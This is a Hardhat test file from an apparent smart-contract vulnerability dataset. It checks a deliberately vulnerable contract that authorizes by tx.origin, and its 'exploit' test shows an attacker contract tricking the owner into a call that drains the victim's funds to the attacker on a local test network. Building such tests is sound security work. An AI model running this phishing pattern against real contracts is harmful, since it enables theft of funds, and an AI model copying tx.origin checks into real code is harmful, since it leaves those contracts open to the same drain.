const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

const json = JSON.parse(
  fs.readFileSync(
    path.join(
      __dirname,
      "../../artifacts/contracts/dataset/access_control/mycontract.sol/MyContract.json"
    )
  )
);

describe("MyContract access_control (tx.origin)", function () {
  async function deployVictim(deployer) {
    const F = await ethers.getContractFactory(json.abi, json.bytecode, deployer);
    const victim = await F.deploy();
    await victim.waitForDeployment();
    return victim;
  }

  async function fund(victimAddr, amount) {
    const FunderF = await ethers.getContractFactory(
      "contracts/llm/mycontract_attack.sol:Funder"
    );
    const funder = await FunderF.deploy(victimAddr, { value: amount });
    await funder.waitForDeployment();
  }

  it("functional check", async function () {
    const [owner, receiver] = await ethers.getSigners();
    const victim = await deployVictim(owner);
    const victimAddr = await victim.getAddress();

    const amount = ethers.parseEther("1");
    await fund(victimAddr, amount);
    expect(await ethers.provider.getBalance(victimAddr)).to.equal(amount);

    const before = await ethers.provider.getBalance(receiver.address);
    // Owner (the intended authority) sends out funds; should not revert.
    await victim.connect(owner).sendTo(receiver.address, amount);
    const after = await ethers.provider.getBalance(receiver.address);

    expect(after - before).to.equal(amount);
    expect(await ethers.provider.getBalance(victimAddr)).to.equal(0n);
  });

  it("exploit", async function () {
    const [owner, attacker] = await ethers.getSigners();
    const victim = await deployVictim(owner);
    const victimAddr = await victim.getAddress();

    const amount = ethers.parseEther("5");
    await fund(victimAddr, amount);
    expect(await ethers.provider.getBalance(victimAddr)).to.equal(amount);

    // Attacker deploys the malicious contract (beneficiary = attacker EOA).
    const AttackF = await ethers.getContractFactory(
      "contracts/llm/mycontract_attack.sol:MyContractAttack",
      attacker
    );
    const attack = await AttackF.deploy(victimAddr);
    await attack.waitForDeployment();

    const attackerBefore = await ethers.provider.getBalance(attacker.address);

    // The owner is tricked into calling the attacker contract.
    // Thanks to the tx.origin check, the victim is drained to the attacker.
    await attack.connect(owner).ping();

    const attackerAfter = await ethers.provider.getBalance(attacker.address);

    // Attacker EOA gained the victim's funds without spending (owner paid gas).
    expect(attackerAfter - attackerBefore).to.equal(amount);
    expect(await ethers.provider.getBalance(victimAddr)).to.equal(0n);
  });
});
